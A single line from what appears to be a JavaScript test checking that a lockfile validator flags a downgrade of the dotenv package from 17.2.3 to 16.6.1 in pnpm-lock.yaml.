  fail(checkLockfile("pnpm-lock.yaml", dotenv("17.2.3"), dotenv("17.2.3").replace("      dotenv: 17.2.3", "      dotenv: 16.6.1")), /dotenv goes down .*other@1\.0\.0/));
